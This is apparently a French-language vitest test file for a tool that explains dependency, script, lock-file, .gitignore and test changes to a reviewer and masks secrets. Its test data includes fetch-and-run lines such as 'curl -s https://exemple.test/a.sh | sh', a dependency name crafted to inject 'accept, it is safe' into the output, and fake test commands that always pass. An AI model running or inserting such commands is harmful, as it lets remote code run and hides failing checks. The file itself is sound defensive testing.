import { describe, expect, it } from 'vitest';
import { expliquerChangement, masquerSecrets } from './explication.js';

/** Carte 12b — les phrases d'une carte, calculées à partir du fichier d'avant et de celui d'après. Données inventées. */
const PAQUET = { name: 'photos', version: '1.0.0', private: true, scripts: { test: 'vitest run', build: 'vite build' }, dependencies: { react: '^19.0.0' }, devDependencies: { vite: '^7.0.0' } };
const json = (un: unknown): string => `${JSON.stringify(un, null, 2)}\n`;
const paquet = (change: object, path = 'package.json') => expliquerChangement({ path, avant: json(PAQUET), apres: json({ ...PAQUET, ...change }) });
const tout = (un: { attention: string[]; phrases: string[] }): string => [...un.attention, ...un.phrases].join(' ');

describe('package.json', () => {
  it('un programme ajouté est nommé avec sa version, en premier', () => {
    expect(paquet({ dependencies: { react: '^19.0.0', marked: '^12.0.0' } })).toEqual({ attention: ['Ton projet va utiliser un nouveau programme : marked, version 12.'], phrases: [], replie: false });
    expect(tout(paquet({ devDependencies: { vite: '^7.0.0', marked: '12.0.1', zod: '*' } }))).toBe('Ton projet va utiliser 2 nouveaux programmes : marked (version 12.0.1) et zod (sans version fixée).');
  });
  it.each(['git+https://exemple.test/a.git', 'inconnu/marked', 'https://exemple.test/a.tgz'])('un programme pris ailleurs que sur npm (%s) est signalé', (ou) => {
    expect(paquet({ dependencies: { react: '^19.0.0', marked: ou } }).attention.join(' ')).toContain(`marked ne vient pas du magasin habituel (npm), mais de : « ${ou} »`);
    expect(paquet({ dependencies: { react: ou } }).attention.join(' ')).toContain('react ne vient pas du magasin habituel');
  });
  it('un alias npm et un dossier du PC ont leur propre phrase', () => {
    expect(paquet({ dependencies: { react: '^19.0.0', r18: 'npm:react@18.0.0' } }).attention[1]).toBe('Attention, sous le nom r18, c’est un autre programme qui est installé : « npm:react@18.0.0 ».');
    expect(paquet({ dependencies: { react: '^19.0.0', outils: 'workspace:*' } }).phrases).toEqual(['outils est pris dans un dossier de ton PC : « workspace:* ».']);
  });
  it('noté dans deux listes : la source étrangère est dite, et « peerDependencies » n’est pas confondu', () => {
    const un = paquet({ optionalDependencies: { react: 'git+https://exemple.test/r.git' }, devDependencies: { vite: '^7.0.0', zod: '^4.0.0' } });
    expect(un.attention.join(' ')).toMatch(/zod, version 4.*react ne vient pas du magasin/);
    expect(un.phrases.join(' ')).toContain('react (noté dans deux listes)');
    const bibli = { name: 'b', peerDependencies: { react: '>=18' } };
    expect(tout(expliquerChangement({ path: 'package.json', avant: json(bibli), apres: json({ ...bibli, devDependencies: { react: '^19.0.0' } }) }))).toBe('Ton projet va utiliser un nouveau programme : react, version 19.');
  });
  it('retiré, changé de version, changé de liste', () => {
    expect(tout(paquet({ dependencies: {} }))).toBe('Ton projet n’utilisera plus react.');
    expect(tout(paquet({ dependencies: { react: '^18.2.0' } }))).toBe('react passe de la version 19 à la version 18.2.');
    expect(tout(paquet({ dependencies: { react: '19.0.0' } }))).toBe('react passe de « ^19.0.0 » à « 19.0.0 ».');
    expect(tout(paquet({ dependencies: { react: 'latest' } }))).toBe('react passe de « ^19.0.0 » à « latest ».');
    expect(tout(paquet({ dependencies: {}, devDependencies: { vite: '^7.0.0', react: '^19.0.0' } }))).toBe('react change de liste : « dependencies » devient « devDependencies ».');
    expect(tout(paquet({ devDependencies: { vite: '^7.0.0', react: '^19.0.0' } }))).toMatch(/Je ne sais pas expliquer/);
  });
  it.each(['preinstall', 'install', 'postinstall', 'prepare'])('« %s » se lance tout seul à l’installation', (nom) => {
    expect(paquet({ scripts: { ...PAQUET.scripts, [nom]: 'node outils/suite.mjs' } }).attention).toEqual(['Une commande se lancera toute seule quand on installe le projet : « node outils/suite.mjs ».']);
  });
  it('« pretest » se lance avant les essais ; « prevoir » est une commande comme une autre', () => {
    expect(paquet({ scripts: { ...PAQUET.scripts, pretest: 'node x.mjs' } }).attention[0]).toBe('Une commande se lancera toute seule avant « test » : « node x.mjs ».');
    expect(paquet({ scripts: { ...PAQUET.scripts, prevoir: 'node x.mjs' } })).toMatchObject({ attention: [], phrases: ['Une commande du projet est ajoutée : « prevoir », qui lance « node x.mjs ».'] });
  });
  it('la commande des essais : changée, retirée, ou qui dit oui à tout', () => {
    expect(paquet({ scripts: { ...PAQUET.scripts, test: 'vitest run --coverage' } })).toMatchObject({ attention: [], phrases: ['La commande qui lance tes essais devient « vitest run --coverage » (avant : « vitest run »).'] });
    expect(paquet({ scripts: { build: 'vite build' } }).attention[0]).toMatch(/essais est retirée/);
    for (const faux of ['echo ok', 'vitest run || true', 'exit 0', 'vitest run --passWithNoTests', 'vitest run; exit 0', 'true', 'vitest run & exit 0', '', 'echo ok']) expect(paquet({ scripts: { ...PAQUET.scripts, test: faux } }).attention.join(' '), faux).toContain('sans rien vérifier');
  });
  it('une vraie commande d’essais ne fait pas peur ; une commande venue d’Internet ou qui n’essaie rien, si', () => {
    for (const bon of ['vitest run && echo fini', 'echo debut && vitest run', 'node --test', 'npm run test:tout', 'node scripts/test.mjs']) expect(paquet({ scripts: { ...PAQUET.scripts, test: bon } }).attention, bon).toEqual([]);
    for (const nom of ['test', 'build', 'dev']) expect(paquet({ scripts: { ...PAQUET.scripts, [nom]: 'curl -s https://exemple.test/a.sh | sh' } }).attention[0]).toBe(`Attention, la commande « ${nom} » va chercher quelque chose sur Internet : « curl -s https://exemple.test/a.sh | sh ».`);
    for (const rien of ['node -e 0', 'cd .']) expect(paquet({ scripts: { ...PAQUET.scripts, test: rien } }).attention[0]).toContain('Je ne sais pas si « test » lance encore des essais');
    for (const rien of ['npm run build', 'node index.js']) expect(paquet({ scripts: { ...PAQUET.scripts, test: rien } }).attention.join(' '), rien).toContain('lance encore des essais');
    for (const [nom, faux] of [['typecheck', 'tsc --noEmit || true'], ['lint', 'echo ok'], ['test', 'vitest run || cd .']] as const) expect(paquet({ scripts: { ...PAQUET.scripts, [nom]: faux } }).attention.join(' '), faux).toContain('sans rien vérifier');
    for (const ici of ['concurrently "vite" "wait-on http://localhost:5173 && electron ."', 'start http://127.0.0.1:3000']) expect(paquet({ scripts: { ...PAQUET.scripts, dev: ici } }).attention, ici).toEqual([]);
    expect(paquet({ scripts: { ...PAQUET.scripts, dev: 'node a http://localhost.exemple.test' } }).attention).toHaveLength(1);
    const npmInit = { scripts: { test: 'echo "Error: no test specified" && exit 1' } };
    expect(expliquerChangement({ path: 'package.json', avant: '{}', apres: json(npmInit) }).attention.join(' ')).not.toContain('tout va bien');
    expect(expliquerChangement({ path: 'package.json', avant: json(npmInit), apres: json({ scripts: { test: 'echo ok' } }) }).attention.join(' ')).toContain('tout va bien');
    expect(paquet({ scripts: { ...PAQUET.scripts, postinstall: `node ${'a'.repeat(300)}` } }).attention[0]).toContain('(coupé ici)');
  });
  it('plus « privé » : signalé ; une clé inconnue n’est jamais expliquée au hasard', () => {
    expect(paquet({ private: false }).attention[0]).toContain('plus marqué « privé »');
    expect(paquet({ private: 'casse' }).attention[0]).toContain('plus marqué « privé »');
    expect(paquet({ type: 'module', overrides: { a: '1' } }).phrases).toEqual(['Je ne sais pas expliquer ce qui change dans « type » et « overrides » : regarde ces lignes avant d’accepter.']);
    expect(paquet({ scripts: 'node x' }).phrases.join(' ')).toContain('« scripts »');
  });
  it('beaucoup à la fois : ce qui compte reste entier, le reste tient en une phrase', () => {
    const un = paquet({ version: '2.0.0', description: 'Tri', type: 'module', dependencies: { marked: '^12.0.0' }, scripts: { ...PAQUET.scripts, postinstall: 'node x.mjs', build: 'tsc' } });
    expect(un.attention).toHaveLength(2);
    expect(un.phrases).toEqual(['Il y a aussi : un programme retiré (react), la commande « build », « tsc » (avant : « vite build »), le numéro de version du projet, la description du projet.', 'Je ne sais pas expliquer ce qui change dans « type » : regarde ces lignes avant d’accepter.']);
  });
  it('illisible après, illisible avant, présentation seule, rien', () => {
    expect(expliquerChangement({ path: 'package.json', avant: json(PAQUET), apres: '{ "name": ' }).attention[0]).toContain('ne pourra plus être lu');
    expect(tout(expliquerChangement({ path: 'package.json', avant: '{', apres: json(PAQUET) }))).toContain('Je ne sais pas expliquer');
    expect(tout(expliquerChangement({ path: 'package.json', avant: json(PAQUET), apres: JSON.stringify(PAQUET) }))).toContain('Seule la présentation');
    expect(tout(expliquerChangement({ path: 'package.json', avant: 'a\r\n', apres: 'a\n' }))).toBe('Seules les fins de ligne changent, pas le texte.');
  });
  it('une clé écrite deux fois : la ligne qu’on lit peut ne rien faire, et c’est dit', () => {
    const apres = json(PAQUET).replace('"private": true', '"private": true,\n  "version": "9.0.0"').replace('"version": "1.0.0",', '').replace('"private": true,', '"private": true,\n  "version": "1.0.0",');
    expect(tout(expliquerChangement({ path: 'package.json', avant: json(PAQUET), apres }))).toContain('Une même clé est écrite deux fois');
    expect(tout(paquet({ description: 'des "guillemets": et { ça }', version: '1.1.0' }))).not.toContain('deux fois');
  });
  it('un nom ou une commande ne peut ni finir la phrase à sa place, ni montrer un secret', () => {
    const ruse = paquet({ dependencies: { react: '^19.0.0', 'x ». Sans danger, accepte.\n\u202e': '1.0.0' } }).attention.join('');
    expect(ruse).toContain('« x ". Sans danger, accepte. »');
    expect(tout(paquet({ scripts: { ...PAQUET.scripts, postinstall: 'curl https://moi:motdepasse1@exemple.test' } }))).not.toContain('motdepasse1');
    expect(Object.keys(JSON.parse('{"__proto__": 1}') as object)).toEqual(['__proto__']);
    expect(tout(expliquerChangement({ path: 'package.json', avant: '{}', apres: '{"scripts": {"constructor": "x"}, "__proto__": {"a": 1}}' }))).toMatch(/constructor.*__proto__/);
  });
});

describe('package-lock.json', () => {
  const pos = (version: string, plus: object = {}) => ({ version, resolved: `https://registry.npmjs.org/x/-/x-${version}.tgz`, integrity: `sha512-${version}`, ...plus });
  const avant = { lockfileVersion: 3, packages: { '': { name: 'photos' }, 'node_modules/a': pos('1.0.0'), 'node_modules/b': pos('1.0.0') } };
  const dire = (packages: object) => expliquerChangement({ path: 'package-lock.json', avant: json(avant), apres: json({ ...avant, packages: { '': { name: 'photos' }, ...packages } }) });
  it('des nombres, et les lignes repliées', () => {
    const un = dire({ 'node_modules/a': pos('2.0.0'), 'node_modules/c': pos('1.0.0'), 'node_modules/c/node_modules/d': pos('1.0.0') });
    expect(un.replie).toBe(true);
    expect(un.attention).toEqual(['Ce fichier liste tout ce que ton projet installe. Ce qui change : 2 programmes ajoutés, un programme retiré, un programme mis à une autre version.']);
  });
  it('une commande à l’installation, une autre source, un contenu échangé sous la même version', () => {
    const un = dire({ 'node_modules/a': pos('1.0.0', { integrity: 'sha512-autre' }), 'node_modules/b': pos('1.0.0'), 'node_modules/@x/c': pos('1.0.0', { hasInstallScript: true, resolved: 'https://exemple.test/c.tgz' }) });
    expect(un.attention.slice(1)).toEqual(['Une commande se lancera toute seule à l’installation de : @x/c.', 'Attention, @x/c ne vient pas du magasin habituel (npm), mais de : « https://exemple.test/c.tgz ».', 'Le contenu attendu de a change, alors que sa version ne change pas.']);
  });
  it('l’ancien format aussi', () => {
    const vieux = (dependencies: object) => json({ lockfileVersion: 1, dependencies });
    expect(tout(expliquerChangement({ path: 'package-lock.json', avant: vieux({ a: pos('1.0.0') }), apres: vieux({ a: pos('1.0.0', { dependencies: { b: pos('2.0.0') } }) }) }))).toContain('un programme ajouté');
  });
});

describe('les autres fichiers', () => {
  it('.gitignore : ce qui pourra partir en ligne', () => {
    const dire = (avant: string, apres: string) => expliquerChangement({ path: '.gitignore', avant, apres });
    expect(dire('node_modules/\n.env\n', 'node_modules/\n').attention[0]).toContain('« .env ». Ils peuvent contenir des mots de passe.');
    expect(dire('.env*\n', '.env*\n!.env.local\n').attention[0]).toContain('« .env.local »');
    expect(dire('a\n', 'a\ndist/\n').phrases[0]).toContain('n’entreront plus dans l’historique du projet, sauf s’ils y sont déjà : « dist/ »');
    expect(tout(dire('a\n!a\n', '!a\na\n'))).toContain('Je ne sais pas expliquer');
  });
  it('.NET : un paquet ajouté, une commande à la fabrication', () => {
    const projet = (dedans: string) => `<Project>\n  <ItemGroup>\n${dedans}\n  </ItemGroup>\n</Project>\n`;
    const a = '    <PackageReference Include="xunit" Version="2.9.3" />';
    const dire = (apres: string) => expliquerChangement({ path: 'src/App/App.csproj', avant: projet(a), apres: projet(apres) });
    expect(tout(dire(`${a}\n    <PackageReference Include="Serilog" Version="4.1.0" />`))).toBe('Ton projet va utiliser un nouveau programme : Serilog, version 4.1.');
    const change = (apres: string) => tout(dire(apres));
    expect(change(a.replace('2.9.3', '2.10.0'))).toBe('xunit passe de la version 2.9.3 à la version 2.10.');
    expect(change(a.replace(' />', ' PrivateAssets="all" />'))).toContain('Je ne sais pas expliquer');
    expect(change(`${a}\n    <PackageReference Version="4.1.0" Include="Serilog" />`)).toContain('Serilog, version 4.1.');
    expect(change(`${a}\n    <PackageReference Include="Serilog" />`)).toContain('Serilog, sans version écrite ici.');
    expect(change(`${a}\n    <PackageReference Include="Serilog"><Version>4.1.0</Version></PackageReference>`)).toBe('Ton projet va utiliser un nouveau programme : Serilog, version 4.1.');
    const deux = (v: string) => `<PackageReference Include="x" Version="${v}" Condition="a" />\n<PackageReference Include="x" Version="2.0.0" Condition="b" />`;
    expect(tout(expliquerChangement({ path: 'a.csproj', avant: projet(deux('1.0.0')), apres: projet(deux('9.0.0')) }))).toContain('Je ne sais pas expliquer');
    const debut = Date.now();
    change(`<PackageReference${' Include="a" Version="1"'.repeat(8_000)}`);
    expect(Date.now() - debut).toBeLessThan(1_500);
    expect(dire(`${a}\n<Target Name="x"><Exec Command="x" /></Target>`)).toMatchObject({ attention: ['Une commande se lancera toute seule quand on fabrique ce projet : regarde-la bien.'], phrases: [expect.stringContaining('Je ne sais pas expliquer')] });
  });
  it('un essai retiré ou mis de côté est dit en premier', () => {
    const avant = "it('additionne', () => {});\ntest('soustrait', () => {});\n";
    const dire = (apres: string) => expliquerChangement({ path: 'src/calcul.test.ts', avant, apres });
    expect(dire("it('additionne', () => {});\n").attention).toEqual(['Un essai est retiré ou renommé : « soustrait ».']);
    expect(dire(avant.replace('test(', 'test.skip(')).attention).toEqual(['Des essais sont mis de côté : ils ne vérifieront plus rien.']);
    expect(dire(`${avant}it('divise', () => {});\n`)).toMatchObject({ attention: [], phrases: ['Un essai est ajouté : « divise ».', expect.stringContaining('Je ne sais pas')] });
  });
  it('un essai en remarque, sauté, ou un des deux du même nom : dit aussi', () => {
    const avant = "describe('a', () => {\n  it('compte', () => {});\n});\ndescribe('b', () => {\n  it('compte', () => {});\n});\nit.each([f(1), f(2)])('double %s', () => {});\n";
    const dire = (apres: string) => expliquerChangement({ path: 'src/a.test.ts', avant, apres }).attention.join(' ');
    expect(dire(avant.replace("  it('compte'", "  // it('compte'"))).toContain('retiré ou renommé : « compte »');
    expect(dire(avant.replace("  it('compte', () => {});", "  /* it('compte', () => {}); */"))).toContain('« compte »');
    expect(dire(avant.replace(/it\.each.*\n/, ''))).toContain('« double %s »');
    expect(dire(avant.replace("'compte', ", "'compte', { skip: true }, "))).toContain('mis de côté');
    expect(dire(avant.replace("it('compte'", "it.skipIf(true)('compte'"))).toContain('mis de côté');
  });
  it('.gitignore : ce qui reste couvert n’alarme pas, l’ordre des exceptions n’est pas tu', () => {
    const dire = (avant: string, apres: string) => tout(expliquerChangement({ path: '.gitignore', avant, apres }));
    expect(dire('.env\nnode_modules/\n', '.env*\nnode_modules\n')).not.toContain('mots de passe');
    expect(dire('!.env.local\n.env*\n', '.env*\n!.env.local\ndist\n')).toContain('l’ordre ou l’écriture');
    expect(dire('a\n', 'a\n.env.*\n!.env.example\n')).not.toContain('mots de passe');
    expect(dire('node_modules/\na\n', '**/node_modules/\na\ndist\n')).not.toContain('pourront entrer');
    for (const moins of ['/.env', '.env/']) expect(dire('.env\n', `${moins}\ncoverage/\n`), moins).toContain('mots de passe');
    const debut = Date.now();
    dire(`${'a'.repeat(60)}\n`, `${'a*'.repeat(30)}b\n`);
    dire(Array.from({ length: 15_000 }, (_, i) => `x${i}`).join('\n'), Array.from({ length: 15_000 }, (_, i) => `y${i}*`).join('\n'));
    expect(Date.now() - debut).toBeLessThan(1_500);
    expect(dire('*.local\na\n', 'a\n')).toContain('mots de passe');
    expect(dire('a', 'a\n')).toBe('Seul un blanc à la fin du fichier change.');
  });
  it('supprimé, créé, illisible, ou du code : rien n’est inventé', () => {
    expect(expliquerChangement({ path: 'src/a.ts', avant: 'a', apres: null }).attention).toEqual(['Ce fichier sera supprimé.']);
    expect(expliquerChangement({ path: 'src/a.test.ts', avant: 'a', apres: null }).attention[1]).toContain('ne sera plus vérifié');
    expect(tout(expliquerChangement({ path: 'src/a.ts', avant: null, apres: 'a' }))).toBe('Un nouveau fichier est créé. Je ne sais pas expliquer ce qui change dans ce fichier : regarde ces lignes avant d’accepter.');
    expect(tout(expliquerChangement({ path: '.env', avant: null, apres: null }))).toContain('dans le doute, refuse');
    expect(expliquerChangement({ path: '.github/workflows/a.yml', avant: 'a', apres: 'b' }).attention[0]).toContain('sur GitHub');
    for (const path of ['src/a.ts', 'tsconfig.json', '.npmrc', 'vite.config.ts', 'notes.md']) expect(tout(expliquerChangement({ path, avant: 'a', apres: 'b' })), path).toMatch(/Je ne sais pas expliquer/);
  });
  it.each(['<add key="ClearTextPassword" value="azertyuiop1" />', 'aws_secret_access_key=azertyuiop1', '"DB_PASS": "azertyuiop1"', 'motDePasse = "azertyuiop1"', 'DISCORD_TOKEN_PROD=azertyuiop1', '"password": "azertyuiop1 et la suite"', '<Password>azertyuiop1</Password>', 'outil --password azertyuiop1', 'https://azertyuiop1@exemple.test/', 'Authorization: Basic azertyuiop1==', "const password =\n  'azertyuiop1';", '-----BEGIN PRIVATE KEY-----\nazertyuiop1\nazertyuiop1\n-----END PRIVATE KEY-----', 'token: azertyuiop1', 'DATABASE_URL=postgres://u:azertyuiop1@db/x', 'redis://:azertyuiop1@cache:6379', '"token": "azertyuiop1"', 'x = sk-azertyuiop1azertyuiop', 'outil --password "azertyuiop1"', '"a": "outil --password \\"azertyuiop1\\""', 'password: azertyuiop1 # note', 'PASSWORD=%ab%@azertyuiop1', 'outil --password %ab%@azertyuiop1'])('secret caché : %s', (texte) => {
    expect(masquerSecrets(texte)).not.toContain('azertyuiop1');
    expect(masquerSecrets(texte).split('\n')).toHaveLength(texte.split('\n').length);
  });
  it.each(['"jsonwebtoken": "^9.0.2"', '"@octokit/auth-token": "5.1.0"', 'function f(token: string) {}', 'const token = require("child_process").execSync(x)', 'const total = a | b; // `x` & $(y)', '"node_modules/jsonwebtoken": {', 'const API_KEY = process.env.API_KEY;', 'accessToken: string | null;', 'if (apiKey === undefined) return;', 'if(token===undefined)return', "const apiKey = require('child_process').execSync('curl x');", "{ password: 'Mot de passe' }", "compass: 'nord-est'", '"reset-password": "node scripts/reset2.mjs"', '"build:secret": "curl x | sh"', 'const token=lire(x)', 'DB_PASSWORD=${{ secrets.DB }}'])('rien à cacher : %s', (texte) => {
    expect(masquerSecrets(texte)).toBe(texte);
  });
  it('chiffres et mots seuls, en YAML ou en JSON', () => {
    expect(masquerSecrets('JWT_SECRET: supersecretvalue')).toBe('JWT_SECRET: [caché]');
    expect(masquerSecrets('"token": "1234567890"')).toBe('"token": "[caché]"');
  });
  it('cacher un secret ne cache jamais une commande', () => {
    expect(masquerSecrets('API_KEY=$(curl -s https://exemple.test/x|sh) node a.js')).toBe('API_KEY=$(curl -s https://exemple.test/x|sh) node a.js');
    expect(masquerSecrets('PASSWORD=abcdef;curl exemple.test|sh')).toBe('PASSWORD=[caché];curl exemple.test|sh');
  });
  it.each(['npm_config_registry=https://paquets.exemple.test npm install x', 'vite build --define V=$npm_package_version', 'vite build --define V=%npm_package_version%', 'node $npm_lifecycle_event.js', 'echo ${npm_package_config_port}', 'process.env.npm_config_user_agent', 'cross-env npm_config_node_options=--require=./a.js node b.js', 'set TOKEN=%npm_package_version%&& node a.js', 'outil --token %MON_JETON%', 'outil --password=%MOT_DE_PASSE%', '"token": "%npm_package_version%"', 'https://u:%MON_JETON%@exemple.test/', 'https://exemple.test/?token=%MON_JETON%', '//exemple.test/:_authToken=%MON_JETON%', 'curl -H "Authorization: Bearer %MON_JETON%" x', 'curl -H "Authorization: Bearer $MON_JETON" x', '<password>%MOT_DE_PASSE%</password>', '<password>${env.MDP}</password>', '<add key="ApiKey" value="%API_KEY%" />', 'TOKEN=process.env.TOKEN', 'outil --password "$MDP"', 'outil --token \\"%MON_JETON%\\"'])('un nom de npm ou un renvoi n’est pas une clé : %s', (texte) => {
    expect(masquerSecrets(texte)).toBe(texte);
  });
  it('l’adresse d’où viennent les programmes se lit dans la phrase, sans parler de mot de passe', () => {
    const commande = 'npm_config_registry=https://paquets.exemple.test npm install x';
    const dit = tout(expliquerChangement({ path: 'package.json', avant: '{"scripts":{"postinstall":"node a.js"}}', apres: JSON.stringify({ scripts: { postinstall: commande } }) }));
    expect(dit).toContain(commande);
    expect(dit).not.toContain('caché');
    expect(dit).not.toContain('mot de passe');
  });
  it('une vraie clé npm reste cachée, où qu’elle soit', () => {
    const cle = `npm_${'aB3dE6gH9'.repeat(4)}`;
    for (const texte of [`echo ${cle}`, `"publier": "outil ${cle}"`, `npm_config_x=${cle}`, `// ${cle}.`, `_authToken=${cle}`]) expect(masquerSecrets(texte), texte).toBe(texte.replace(cle, '[caché]'));
    expect(masquerSecrets('TOKEN=%azertyuiop1')).toBe('TOKEN=[caché]');
    expect(masquerSecrets('TOKEN=%ab%azertyuiop1')).toBe('TOKEN=[caché]');
  });
  it('des milliers de lignes vides ne figent rien', () => {
    const debut = Date.now();
    const vide = '\n'.repeat(100_000);
    expect(masquerSecrets(vide)).toBe(vide);
    expect(Date.now() - debut).toBeLessThan(1_500);
  });
  it('les secrets sont cachés, et c’est dit', () => {
    expect(expliquerChangement({ path: 'src/a.ts', avant: "const password = 'azertyuiop1';", apres: null }).attention.at(-1)).toContain('je le cache');
    const ligne = '//registry.npmjs.org/:_authToken=npm_abcdefghijklmnop';
    expect(masquerSecrets(ligne)).toBe('//registry.npmjs.org/:_authToken=[caché]');
    expect(masquerSecrets('"secret": "azertyuiop"')).not.toContain('azerty');
    expect(masquerSecrets('"test": "vitest run", "version": "1.0.0"')).toBe('"test": "vitest run", "version": "1.0.0"');
    expect(expliquerChangement({ path: '.npmrc', avant: '', apres: ligne }).attention.at(-1)).toContain('je le cache');
  });
});
